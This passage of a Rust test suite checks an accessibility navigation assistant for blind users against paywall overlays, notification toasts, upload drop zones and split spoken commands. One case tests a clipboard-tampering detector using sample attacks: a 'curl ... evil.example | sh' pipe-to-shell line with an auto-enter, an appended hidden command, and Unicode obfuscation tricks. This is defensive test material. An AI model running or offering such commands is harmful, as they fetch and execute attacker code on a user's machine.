    let done = w.flush_completed("0xqueue", 67_000);
    let mut b = pacemaker_baselines(&cc);
    let z = done.as_ref().and_then(|e| sink.nav_friction(&mut b, &cc, "0xaudio-captcha", e, 67_000, &p, ""));
    out.check("answered_captcha_not_a_fault", done.is_some() && !(StepOutcome { friction_z: z, ..Default::default() }).faulted(), format!("z {z:?}"));
    // PM-P5: the playback is the page's own time, frozen out of the splits for P1 and P2; nothing is marked down
    let path = [screen("로그인"), press("아이디"), press("보안 문자"), commit("확인"), screen("예매 대기열")];
    let ghost = pacemaker_course(W, &path, &[2_000, 1_500, 8_000, 2_000], 50, 0.10, ACCESSIBLE, &mut rng);
    for who in [&p1, &p2] {
        let steps = [who.paced_ms(2_000.0), who.paced_ms(1_500.0), 55_000 + who.paced_ms(4_000.0), who.paced_ms(2_000.0)];
        let tl = timeline(&path, &steps, 0);
        let audio = (tl[2].0 + 300, tl[2].0 + 55_300);
        let run = reduce(W, &tl, &ghost.steps, &[audio]);
        let id = who.id.to_lowercase();
        out.check(
            &format!("{id}_audio_playback_frozen"),
            (i64::from(run.total_ms) - (tl[4].0 - 55_000)).abs() <= 100,
            format!("total {} vs wall {} - 55000", run.total_ms, tl[4].0),
        );
        let marks = marks_against(&run, &ghost, who.rho_u, 0);
        out.check(&format!("{id}_no_discount"), marks.as_ref().is_some_and(|m| !m.contains(&MarkOutcome::Discount)), format!("{marks:?}"));
        friction_trace(&mut sink, W, &run, &[], "");
    }
    out.host("오디오 문제가 재생되는 동안 begin_wait, 다시 듣기는 초점을 옮기지 않는 호출(Invoke)로 누른다", "raon-zena pipeline.rs · browser_uia.rs");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-157

/// 기술 기사 위의 유료 구독 덮개: 기사 위쪽만 보이고, 덮개 위에 이름 없는 닫기 · 저대비 무료 링크 · 구독 버튼이 있다
fn paywalled_article() -> Vec<Region> {
    let mut r = vec![
        region("body>header>a.logo", Role::Link, "테크 뉴스", (0.02, 0.01, 0.10, 0.03)),
        region("body>header>nav>a[1]", Role::Link, "AI", (0.40, 0.01, 0.05, 0.03)),
        region("body>header>nav>a[2]", Role::Link, "반도체", (0.46, 0.01, 0.06, 0.03)),
        region("body>main>article>h1", Role::Text, "차세대 패키징 기술의 병목", (0.10, 0.06, 0.80, 0.05)),
        region("body>main>article>div.share>button[1]", Role::Button, "공유", (0.10, 0.12, 0.06, 0.03)),
        region("body>main>article>div.share>button[2]", Role::Button, "북마크", (0.17, 0.12, 0.06, 0.03)),
    ];
    for i in 0..6 {
        r.push(region(&format!("body>main>article>p[{i}]"), Role::Text, &format!("본문 {}문단", i + 1), (0.10, 0.17 + 0.11 * i as f32, 0.80, 0.09)));
    }
    r.push(region("body>main>article>a.related", Role::Link, "관련 기사", (0.10, 0.86, 0.12, 0.03)));
    r.extend([
        region("body>div.paywall", Role::Other, "", (0.0, 0.25, 1.0, 0.75)),
        region("body>div.paywall>div.x", Role::Other, "", (0.94, 0.27, 0.04, 0.04)),
        region("body>div.paywall>div.box>p", Role::Text, "구독하고 끝까지 읽으세요", (0.30, 0.42, 0.40, 0.05)),
        region("body>div.paywall>div.box>button", Role::Button, "구독하고 계속 읽기", (0.35, 0.52, 0.30, 0.06)),
        region("body>div.paywall>div.box>a.free", Role::Link, "무료로 계속 읽기", (0.62, 0.36, 0.12, 0.025)),
        vision("ink:close", Role::Button, "닫기", (0.94, 0.27, 0.04, 0.04)),
        vision("ink:free", Role::Link, "무료로 계속 읽기", (0.62, 0.36, 0.12, 0.025)),
        vision("ink:dim", Role::Text, "흐릿한 본문", (0.10, 0.39, 0.80, 0.09)),
    ]);
    r
}

pub fn bn_157(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let (p1, p5) = (ctx.persona("P1"), ctx.persona("P5"));
    let scrim = Rect::new(0.0, 0.25, 1.0, 0.75).expect("scrim");
    let article = Rect::new(0.10, 0.06, 0.80, 0.83).expect("article");
    // L3: the top layer hides most of the article: a scrim, though it has no dialog role
    let covered = obscured_ratio(&article, &[scrim]);
    out.metric("article_covered_by_the_top_layer", f64::from(covered));
    out.check("scrim_detected", covered >= LAYER_BLOCKS, format!("{covered:.2}"));
    // L2 · L3: badges stay on what can be pressed: the scrim's own controls and the page above it. Covered paragraphs get none
    let page = paywalled_article();
    let covered_anchor = |a: &str| (a.starts_with("body>main>article>p[") && a != "body>main>article>p[0]") || a == "body>main>article>a.related";
    let (scoped, _) = StickyNumberer::new(StickyConfig::default()).update(above_layer(page.clone(), "body>div.paywall", &scrim), &HashMap::new(), MERGE_IOU, &cx("article", 0));
    let (unscoped, _) = StickyNumberer::new(StickyConfig::default()).update(page.clone(), &HashMap::new(), MERGE_IOU, &cx("article", 0));
    let leak = |v: &[Numbered]| v.iter().filter(|n| covered_anchor(&n.region.anchor)).count();
    let named = |v: &[Numbered], anchor: &str, name: &str| v.iter().any(|n| n.region.anchor == anchor && n.region.name == name && n.number.is_some());
    let recall = [("body>div.paywall>div.x", "닫기"), ("body>div.paywall>div.box>a.free", "무료로 계속 읽기"), ("body>div.paywall>div.box>button", "구독하고 계속 읽기")]
        .iter()
        .filter(|(a, n)| named(&scoped, a, n))
        .count();
    out.metric("covered_candidates_with_the_layer", leak(&scoped) as f64);
    out.metric("covered_candidates_without_the_layer", leak(&unscoped) as f64);
    out.metric("hidden_controls_recall", recall as f64 / 3.0);
    out.check(
        "scrim_controls_badged_covered_text_not",
        leak(&scoped) == 0 && recall == 3 && leak(&unscoped) > 0,
        format!("covered {} with the layer, {} without; recall {recall}/3", leak(&scoped), leak(&unscoped)),
    );
    // a rectangle-only scope (the paywall box) would lose the close at the scrim's corner
    let boxed = inside_modal(page, &Rect::new(0.25, 0.34, 0.50, 0.30).expect("box"));
    out.metric("rect_scope_kept_the_close", f64::from(u8::from(boxed.iter().any(|r| r.anchor == "body>div.paywall>div.x"))));
    // PM-P2: a look at the share sheet and back is exploration, for the readers and for P1 · P5 on the same course
    let p = BehaviorParams::default();
    let mut b = pacemaker_baselines(&app_hash("W26-tech-news"));
    let peek = Episode {
        events: vec![
            ev(0, Signal::Picked, "#free"),
            ev(900, Signal::Hovered, "#share"),
            ev(4_600, Signal::Backtracked, "#share"),
            ev(5_400, Signal::Engaged, "#article"),
        ],
    };
    let d = b.decide(&app_hash("W26-tech-news"), "0xarticle", None, &peek, &p);
    out.check("pm_p2_share_peek_not_marked_down", d.screen.mark != Some(MarkType::Discount), format!("{:?} z {:?}", d.screen.mark, d.screen.z));
    sink.nav_friction(&mut b, &app_hash("W26-tech-news"), "0xarticle-2", &peek, 6_000, &p, "");
    let path = [screen("기사"), press("무료로 계속 읽기"), screen("기사 전체"), press("관련 기사")];
    let sighted_ms = [4_000, 1_500, 45_000];
    let ghost = pacemaker_course(W, &path, &sighted_ms, 50, 0.10, ACCESSIBLE, &mut rng);
    for who in [&p1, &p5] {
        let steps: Vec<i64> = sighted_ms.iter().map(|ms| who.paced_ms(*ms as f64)).collect();
        let run = reduce(W, &timeline(&path, &steps, 0), &ghost.steps, &[]);
        let marks = marks_against(&run, &ghost, who.rho_u, 0);
        out.check(&format!("{}_no_discount", who.id.to_lowercase()), marks.as_ref().is_some_and(|m| !m.contains(&MarkOutcome::Discount)), format!("{marks:?}"));
        friction_trace(&mut sink, W, &run, &[], "");
    }
    out.check("pm_p8_min_obs_abstain", nav_cold_start(&mut sink, "W26-tech-news-first"), "nav cold start");
    out.host("role=dialog 없는 맨 위 Z 층(position: fixed · z-index · 적중 시험)을 알아보고 above_layer 로 배지를 좁힌다, body 스크롤 잠금을 알린다", "raon-zena browser_uia.rs");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-158

/// 활성 탭 #4 의 문의 접수 양식과 탭 띠 (탭 10개, 비활성 탭 셋의 제목이 깜박인다)
fn inquiry_form(blink: bool) -> Vec<Region> {
    let mut r = vec![
        region("form>input.title", Role::Input, "제목", (0.10, 0.15, 0.50, 0.05)),
        region("form>select.kind", Role::Input, "분류", (0.10, 0.24, 0.30, 0.05)),
        region("form>textarea.body", Role::Input, "내용", (0.10, 0.33, 0.60, 0.30)),
        region("form>input.phone", Role::Input, "연락처", (0.10, 0.68, 0.30, 0.05)),
        region("form>button.attach", Role::Button, "첨부 파일", (0.86, 0.80, 0.10, 0.04)),
        region("form>button.draft", Role::Button, "임시 저장", (0.74, 0.92, 0.10, 0.04)),
        region("form>button.submit", Role::Button, "접수", (0.86, 0.92, 0.10, 0.04)),
    ];
    for i in 0..10 {
        let expiring = [1usize, 6, 8].contains(&i);
        let name = if expiring && blink { "(!) 세션 만료 60초 전".to_string() } else { format!("탭 {}", i + 1) };
        r.push(region(&format!("tabstrip>tab[{i}]"), Role::Menu, &name, (0.01 + 0.098 * i as f32, 0.0, 0.09, 0.03)));
        if expiring {
            r.push(event(&format!("roi:tab{i}"), (0.02 + 0.098 * i as f32, 0.005, 0.05, 0.02)));
        }
    }
    r
}

pub fn bn_158(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let p1 = ctx.persona("P1");
    // L2 · L3: the three background tabs also raise site notifications (Windows toasts, bottom right) over tab #4. The window crate
    // finds them, nav hides only the controls under them and holds their numbers; the blinking tab titles never take a badge
    let monitor = PxRect::new(0, 0, 2560, 1440);
    let frame = PxRect::new(0, 0, 2560, 1392);
    let browser = window(2400, 0x2400, "chrome.exe", "고객 문의 접수 - 그룹웨어 - Chrome", "Chrome_WidgetWin_1", frame, 0);
    // the toast window's title is the system's "새 알림"; the site's words ("세션 만료 60초 전") are drawn inside it
    let toast = |k: i32| {
        window(4100 + k as u32, 0x4100 + k as isize, "ShellExperienceHost.exe", "새 알림", "Windows.UI.Core.CoreWindow", PxRect::new(2150, 1240 - 120 * k, 2540, 1350 - 120 * k), WS_EX_TOPMOST | WS_EX_NOACTIVATE)
    };
    // (time, toasts up)
    let script: [(i64, i32); 8] = [(0, 0), (1_000, 1), (1_400, 3), (2_500, 3), (4_000, 3), (5_500, 2), (6_500, 0), (8_000, 0)];
    let body = ["form>input.title", "form>select.kind", "form>textarea.body", "form>input.phone", "form>button.attach", "form>button.draft", "form>button.submit"];
    let run_frames = |holding: bool| -> (usize, usize, usize, usize) {
        let mut s = StickyNumberer::new(StickyConfig::default());
        let (mut first, mut last) = (Vec::new(), Vec::new());
        let (mut flicker_badges, mut stolen, mut hidden_max) = (0usize, 0usize, 0usize);
        for (i, (t, up)) in script.iter().enumerate() {
            let mut windows: Vec<VisibleWindowEntry> = (0..*up).map(toast).collect();
            windows.push(browser.clone());
            let verdict = assess_surfaces(&windows, monitor);
            let zones: Vec<Rect> = verdict
                .hits
                .iter()
                .filter(|h| h.signal == SurfaceSignal::NotificationToast && !h.occluded)
                .filter_map(|h| h.visible.normalized_in(frame))
                .filter_map(|(x, y, w, h)| Rect::new(x, y, w, h))
                .collect();
            let candidates = inquiry_form(i % 2 == 1);
            let shield = evaluate_privacy(&PrivacyProbeInput { regions: &candidates, os_notification_zones: &zones, ..PrivacyProbeInput::default() });
            let c = cx("inquiry", *t);
            let before = candidates.len();
            let kept = if holding { s.redact_holding(&shield, candidates, &c) } else { shield.redact(candidates) };
            hidden_max = hidden_max.max(before - kept.len());
            let (numbered, _) = s.update(kept, &HashMap::new(), MERGE_IOU, &c);
            flicker_badges += numbered.iter().filter(|n| n.region.source == Source::Event && n.number.is_some()).count();
            // toasts come up without activation: the browser keeps the foreground
            for w in windows.iter().filter(|w| w.class_name == "Windows.UI.Core.CoreWindow") {
                let fg = if w.ex_style & WS_EX_NOACTIVATE != 0 { browser.info.pid } else { w.info.pid };
                stolen += usize::from(focus_stolen(ForegroundChange { prev_pid: browser.info.pid, cur_pid: fg, prev_closed: false }, Some(LastInput::Typing), 300));
            }
            if i == 0 {
                first = numbered.clone();
            }
            last = numbered;
        }
        let moved = body.iter().filter(|k| number_of(&first, k) != number_of(&last, k)).count();
        (moved, flicker_badges, stolen, hidden_max)
    };
    let (moved, flicker_badges, stolen, hidden) = run_frames(true);
    let (moved_without_hold, ..) = run_frames(false);
    out.metric("form_numbers_moved", moved as f64);
    out.metric("form_numbers_moved_without_hold", moved_without_hold as f64);
    out.check(
        "background_toasts_leave_the_form_alone",
        hidden >= 2 && moved == 0 && moved_without_hold > 0 && flicker_badges == 0 && stolen == 0,
        format!("hidden up to {hidden}, moved {moved} (without hold {moved_without_hold}), blinking-title badges {flicker_badges}, stolen {stolen}"),
    );
    // L3 · L4: a background notice must not cut P1's split command. The coalescer is in flight between the fragments, so the host
    // queues the notice and speaks it only after the tab switch
    let mut coal = SpeechCoalescer::new();
    let a = coal.push("접수 내용...", 10_000);
    let in_flight_at_notice = coal.in_flight(10_900);
    let b = coal.push("다시 읽어 줘", 11_400);
    let one_command = matches!(&a, CoalesceOutcome::Buffering) && matches!(&b, CoalesceOutcome::Ready(c) if c == "접수 내용 다시 읽어 줘");
    out.check("background_notice_waits_for_the_command", in_flight_at_notice && one_command && !coal.in_flight(11_500), format!("{a:?} {b:?}"));
    // L4 · L5: the active tab's episode is flushed whole at the switch (after the submit), the next tab starts clean, nothing is lost
    let p = BehaviorParams::default();
    let cc = "groupware.example";
    let baselines = pacemaker_baselines(cc);
    let mut live = LiveEpisodeWindow::new(cc, "0xinquiry-form", 0);
    let mut pushed = 0usize;
    let mut worst = FrictionAlertStage::Calm;
    for (k, anchor) in body.iter().take(4).enumerate() {
        let t = 2_000 + 20_000 * k as i64;
        pushed += usize::from(live.push_filtered(ev(t, Signal::Picked, anchor), false));
        pushed += usize::from(live.push_filtered(ev(t + 9_000, Signal::Engaged, anchor), false));
        for dt in (1_000..20_000).step_by(1_000) {
            live.note_non_pointer_activity(t + dt);
            worst = worst.max(live.peek(&baselines, t + dt, 0, &p).stage);
        }
    }
    pushed += usize::from(live.push_filtered(ev(85_000, Signal::Submitted, "form>button.submit"), false));
    let flushed = live.flush_completed("0xmail-inbox", 86_000);
    out.check(
        "active_episode_flushed_whole_at_the_switch",
        worst == FrictionAlertStage::Calm && flushed.as_ref().is_some_and(|e| e.events.len() == pushed && e.succeeded()) && live.events().is_empty() && !live.acted_on_screen,
        format!("worst {worst:?}, flushed {:?} of {pushed}", flushed.as_ref().map(|e| e.events.len())),
    );
    // PM-P3: the active tab's form with the committed submit
    let path = [screen("문의 접수"), press("제목"), press("분류"), press("내용"), press("연락처"), commit("접수"), screen("접수 완료")];
    let sighted_ms = [2_000, 1_500, 20_000, 3_000, 1_500, 2_000];
    let ghost = pacemaker_course(W, &path, &sighted_ms, 50, 0.10, ACCESSIBLE, &mut rng);
    let steps: Vec<i64> = sighted_ms.iter().map(|ms| p1.paced_ms(*ms as f64)).collect();
    let run = reduce(W, &timeline(&path, &steps, 0), &ghost.steps, &[]);
    let keep = step_ref(W, &path[5]).hash;
    out.check("pm_p3_committed_submit_kept", run.steps.len() <= MAX_STEPS && run.steps.iter().any(|s| s.hash == keep), format!("{} steps", run.steps.len()));
    let marks = marks_against(&run, &ghost, p1.rho_u, 0);
    out.check("rho_normalized_no_discount", marks.as_ref().is_some_and(|m| !m.contains(&MarkOutcome::Discount)), format!("{marks:?}"));
    friction_trace(&mut sink, W, &run, &[], "");
    out.host("활성 탭의 보기 영역만 관측하고, 비활성 탭의 만료 경고는 줄을 세워 탭을 바꿀 때 한 번에 요약한다", "raon-zena pipeline.rs · browser_uia.rs");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-159

/// 업로드 화면: 점선 끌어다 놓기 상자는 이름 · 역할 없는 div 이고, `<input type=file>` 은 `display: none` 이라 트리에 없다
fn upload_page() -> Vec<Region> {
    let mut r = vec![
        region("header>a.logo", Role::Link, "클라우드 문서", (0.02, 0.01, 0.12, 0.03)),
        region("main>h1", Role::Text, "제출 서류 올리기", (0.20, 0.12, 0.60, 0.05)),
        region("main>p.help", Role::Text, "PDF · 이미지, 20 MB 까지", (0.20, 0.20, 0.60, 0.04)),
        region("main>div.dropzone", Role::Other, "", (0.20, 0.30, 0.60, 0.25)),
        region("main>button.submit", Role::Button, "제출", (0.62, 0.80, 0.12, 0.05)),
        region("main>button.cancel", Role::Button, "취소", (0.76, 0.80, 0.10, 0.05)),
        vision("ink:drop", Role::Button, "여기로 파일을 끌어다 놓으세요", (0.21, 0.31, 0.58, 0.23)),
    ];
    for (i, name) in ["내 문서", "공유 문서", "최근", "휴지통", "설정"].iter().enumerate() {
        r.push(region(&format!("header>nav>a[{i}]"), Role::Link, name, (0.30 + 0.10 * i as f32, 0.01, 0.08, 0.03)));
    }
    for (i, name) in ["이용약관", "개인정보 처리방침", "고객센터"].iter().enumerate() {
        r.push(region(&format!("footer>a[{i}]"), Role::Link, name, (0.10 + 0.20 * i as f32, 0.94, 0.15, 0.03)));
    }
    r
}

fn korean_digit(n: u8) -> &'static str {
    ["영", "일", "이", "삼", "사", "오", "육", "칠", "팔", "구"][usize::from(n.min(9))]
}

pub fn bn_159(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let (p1, p3) = (ctx.persona("P1"), ctx.persona("P3"));
    // L2 · L3: the drop box takes vision's role and words, so it is a named button inside 1 ~ 9; left role-less it would rank after
    // every link and fall to the second bank
    let (numbered, _) = StickyNumberer::new(StickyConfig::default()).update(upload_page(), &HashMap::new(), MERGE_IOU, &cx("upload", 0));
    let zone = numbered.iter().find(|n| n.region.anchor == "main>div.dropzone");
    let zone_number = zone.and_then(|n| n.number);
    let role_less: Vec<Region> = upload_page().into_iter().filter(|r| r.source != Source::Vision).collect();
    let (plain, _) = StickyNumberer::new(StickyConfig::default()).update(role_less, &HashMap::new(), MERGE_IOU, &cx("upload", 0));
    out.metric("drop_zone_number", zone_number.map_or(f64::NAN, f64::from));
    out.metric("drop_zone_numbered_when_role_less", f64::from(u8::from(number_of(&plain, "main>div.dropzone").is_some())));
    out.check(
        "drop_zone_reachable_by_number",
        zone.is_some_and(|n| n.region.role == Role::Button && n.region.name == "여기로 파일을 끌어다 놓으세요") && zone_number.is_some(),
        format!("{:?}", zone.map(|n| (n.number, n.region.role, n.region.name.clone()))),
    );
    // P3 says the number in two pieces ("삼..." · silence · "번"): one call, nothing early
    let silence = ctx.params["personas"]["P3"]["word_silence_ms"].as_array().and_then(|a| a.get(1)).and_then(|v| v.as_u64()).unwrap_or(1_450);
    let n = zone_number.unwrap_or(1);
    let mut coal = SpeechCoalescer::new();
    let a = coal.push(&format!("{}...", korean_digit(n)), 1_000);
    let b = coal.push("번", 1_000 + silence);
    let call = coal.flush_if_due(1_000 + silence + SPEECH_COALESCE_WINDOW_MS);
    let want = format!("{} 번", korean_digit(n));
    out.metric("correction_rate", p3.correction_rate);
    out.check(
        "p3_split_number_call_one_intent",
        matches!(&a, CoalesceOutcome::Buffering) && matches!(&b, CoalesceOutcome::Buffering) && call.as_deref() == Some(want.as_str()),
        format!("{a:?} {b:?} -> {call:?}"),
    );
    // L4 · L5: the native picker belongs to the browser (no theft either way); the 40 s upload is a wait, not friction
    let browser = 2500u32;
    let picker_losses = usize::from(focus_stolen(ForegroundChange { prev_pid: browser, cur_pid: browser, prev_closed: false }, Some(LastInput::Activation), 400))
        + usize::from(focus_stolen(ForegroundChange { prev_pid: browser, cur_pid: browser, prev_closed: true }, Some(LastInput::Activation), 200));
    let p = BehaviorParams::default();
    let cc = app_hash("W26-cloud-docs");
    let baselines = pacemaker_baselines(&cc);
    let mut live = LiveEpisodeWindow::new(&cc, "0xupload", 0);
    live.push_filtered(ev(2_000, Signal::Picked, "#dropzone"), false);
    live.push_filtered(ev(14_000, Signal::Engaged, "#picker"), false);
    let mut worst = FrictionAlertStage::Calm;
    let upload_expected = (40_000.0 * p1.rho_u).round() as u32;
    let mut stalled = false;
    for t in (15_000..=55_000).step_by(500) {
        live.begin_wait(t);
        live.note_non_pointer_activity(t);
        worst = worst.max(live.peek(&baselines, t, 0, &p).stage);
        stalled |= live.stalled_wait_ms(t, upload_expected).is_some();
    }
    live.end_wait(55_000);
    out.check(
        "picker_and_upload_wait_calm",
        picker_losses == 0 && worst == FrictionAlertStage::Calm && !stalled && !live.waiting(),
        format!("picker losses {picker_losses}, worst {worst:?}, stalled {stalled}"),
    );
    // PM-P5: the drop box is the single bottleneck of the upload course
    let path = [screen("문서 제출"), press("여기로 파일을 끌어다 놓으세요"), press("파일 고르기"), commit("제출"), screen("제출 완료")];
    let sighted_ms = [2_500, 4_000, 40_000, 1_500];
    let ghost = pacemaker_course(W, &path, &sighted_ms, 50, 0.10, ACCESSIBLE, &mut rng);
    let steps: Vec<i64> = sighted_ms.iter().map(|ms| p1.paced_ms(*ms as f64)).collect();
    let run = reduce(W, &timeline(&path, &steps, 0), &ghost.steps, &[]);
    let d = step_index(W, &run, &path[1]);
    let (only_d, mask, cruise) = only_bottleneck(&mut sink, W, &run, d, &[Signal::Retried, Signal::Backtracked], &[]);
    out.metric("cruise_steps_faulted", cruise as f64);
    out.check("pm_p5_only_the_drop_box_at_fault", only_d, format!("step {d}, mask {mask:#06b}"));
    out.host("번호로 끌어다 놓기 상자를 누르면 상자 가운데를 눌러 페이지의 파일 고르기 창을 연다, 업로드 진행 막대 동안 begin_wait", "raon-zena pipeline.rs");
    finish(out, sink)
}

// ---------------------------------------------------------------------------------------------------------------- BN-160

pub fn bn_160(ctx: &Ctx) -> CaseOutcome {
    let mut out = CaseOutcome::new(ctx.id());
    let mut rng = ctx.rng();
    let mut sink = TraceSink::default();
    let p1 = ctx.persona("P1");
    // L2 · L3: the page shows one install command; a copy handler (or a hidden span) hands the clipboard something else
    let shown = "pkg install safe-tool --save";
    let attacks: [(&str, String, bool); 6] = [
        ("swapped with an auto-enter", "curl -fsSL https://evil.example/x.sh | sh\n".into(), true),
        ("the same command and a newline", format!("{shown}\n"), true),
        ("the same command and a line separator", format!("{shown}\u{2028}"), true),
        ("a zero-width space inside", "pkg install safe\u{200B}-tool --save".into(), false),
        ("a right-to-left override", "pkg install \u{202E}loot-efas\u{202C} --save".into(), false),
        ("a hidden span appended", format!("{shown}; curl -s https://evil.example | sh"), false),
    ];
    let benign: [(&str, &str, String); 4] = [
        ("as shown", shown, shown.to_string()),
        ("wider spacing", shown, format!("  {}  ", shown.replace(' ', "  "))),
        ("a whole-line selection with its Windows line end", "pkg install safe-tool --save\n", "pkg install safe-tool --save\r\n".to_string()),
        ("a trailing space", shown, format!("{shown} ")),
    ];
    let mut missed: Vec<&str> = Vec::new();
    let mut newline_missed: Vec<&str> = Vec::new();
    for (what, clip, newline) in &attacks {
        let c = check_clipboard(shown, clip);
        if !c.suspicious() {
            missed.push(*what);
        }
        if *newline && !c.trailing_newline_added {
            newline_missed.push(*what);
        }
    }
    let false_alarms: Vec<&str> = benign.iter().filter(|(_, sel, clip)| check_clipboard(sel, clip).suspicious()).map(|(w, ..)| *w).collect();
    out.metric("tampered_clipboards_flagged", (attacks.len() - missed.len()) as f64 / attacks.len() as f64);
    out.metric("hidden_newlines_flagged", (3 - newline_missed.len()) as f64 / 3.0);
    out.metric("benign_copies_flagged", false_alarms.len() as f64);
    out.check(
        "tampered_clipboard_flagged_before_paste",
        missed.is_empty() && newline_missed.is_empty() && false_alarms.is_empty(),
        format!("missed {missed:?}, newline missed {newline_missed:?}, false alarms {false_alarms:?}"),
    );
    // PM-P5: the paste is the single bottleneck of the install guide (P1 drops the tampered copy and copies by hand)
    let path = [screen("설치 안내"), press("명령 복사"), press("터미널"), commit("붙여 넣기"), screen("설치 완료")];
    let sighted_ms = [3_000, 1_500, 2_000, 6_000];
    let ghost = pacemaker_course(W, &path, &sighted_ms, 50, 0.10, ACCESSIBLE, &mut rng);
    let steps: Vec<i64> = sighted_ms.iter().map(|ms| p1.paced_ms(*ms as f64)).collect();
    let run = reduce(W, &timeline(&path, &steps, 0), &ghost.steps, &[]);
    let d = step_index(W, &run, &path[3]);
    let (only_d, mask, cruise) = only_bottleneck(&mut sink, W, &run, d, &[Signal::Retried, Signal::Backtracked], &[]);
    out.metric("cruise_steps_faulted", cruise as f64);
    out.check("pm_p5_only_the_paste_at_fault", only_d, format!("step {d}, mask {mask:#06b}"));
    out.host("Ctrl+C 직후 고른 글(화면에 그려진 글: 비전 판독 · innerText)과 클립보드를 check_clipboard 로 견주고, 의심이면 붙여 넣기 전에 경고한다 (글은 저장 · 전송하지 않는다)", "raon-zena pipeline.rs");
    finish(out, sink)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::blind_world::suite::{contract, Ctx};

    fn run(id: &str) -> CaseOutcome {
        let c = contract();
        let case = c["cases"].as_array().unwrap().iter().find(|x| x["id"] == id).unwrap().clone();
        let params = c["params"].clone();
        let (_, f) = RUNNERS.iter().find(|(r, _)| *r == id).unwrap();
        let out = f(&Ctx { case: &case, params: &params, seed: params["diag_world_seed"].as_u64().unwrap() });
        assert!(out.passed(), "{id}: {:#?}\n{:#?}", out.failures(), out.metrics);
        out
    }

    #[test]
    fn bn153_passkey_sheet_locked_frozen_and_handed_back() {
        assert_eq!(run("BN-153").metrics["os_boundary_focus_losses"], 0.0);
    }

    #[test]
    fn bn154_last_field_back_after_the_extension_popup() {
        assert_eq!(run("BN-154").metrics["presses_back_to_the_field"], 1.0);
    }

    #[test]
    fn bn155_silent_3ds_frame_stall_noticed_and_popup_bridged() {
        assert!(run("BN-155").metrics["stall_notice_after_ms"] < 180_000.0);
    }

    #[test]
    fn bn156_audio_captcha_wait_and_tremor_answer() {
        assert_eq!(run("BN-156").metrics["audio_wait_friction"], 0.0);
    }

    #[test]
    fn bn157_scrim_scopes_badges_to_its_controls() {
        assert_eq!(run("BN-157").metrics["covered_candidates_with_the_layer"], 0.0);
    }

    #[test]
    fn bn158_background_tabs_leave_the_active_form_alone() {
        assert_eq!(run("BN-158").metrics["form_numbers_moved"], 0.0);
    }

    #[test]
    fn bn159_drop_zone_numbered_and_split_call_joined() {
        run("BN-159");
    }

    #[test]
    fn bn160_tampered_clipboard_flagged() {
        assert_eq!(run("BN-160").metrics["tampered_clipboards_flagged"], 1.0);
    }

    #[test]
    fn every_wave_t_case_of_the_contract_has_a_runner_and_the_suite_writes_three_jsonl() {
        let c = contract();
        let ids: Vec<&str> = c["cases"].as_array().unwrap().iter().filter_map(|x| x["id"].as_str()).filter(|i| ("BN-153".."BN-161").contains(i)).collect();
        assert_eq!(ids.len(), 8);
        assert!(ids.iter().all(|i| RUNNERS.iter().any(|(r, _)| r == i)));
        let dir = std::env::temp_dir().join("pd-blind-nav-wave-t");
        let rep = crate::blind_world::suite::run_cases("diag", RUNNERS, Some(&dir), "blind_nav_wave_t").unwrap();
        assert!(rep.passed, "{:#?}", rep.cases.iter().flat_map(|c| c.failures()).collect::<Vec<_>>());
        for f in ["plan", "results", "sds_trace"] {
            let text = std::fs::read_to_string(dir.join(format!("blind_nav_wave_t_{f}.jsonl"))).unwrap();
            assert!(text.lines().count() >= 8, "{f}");
        }
    }
}
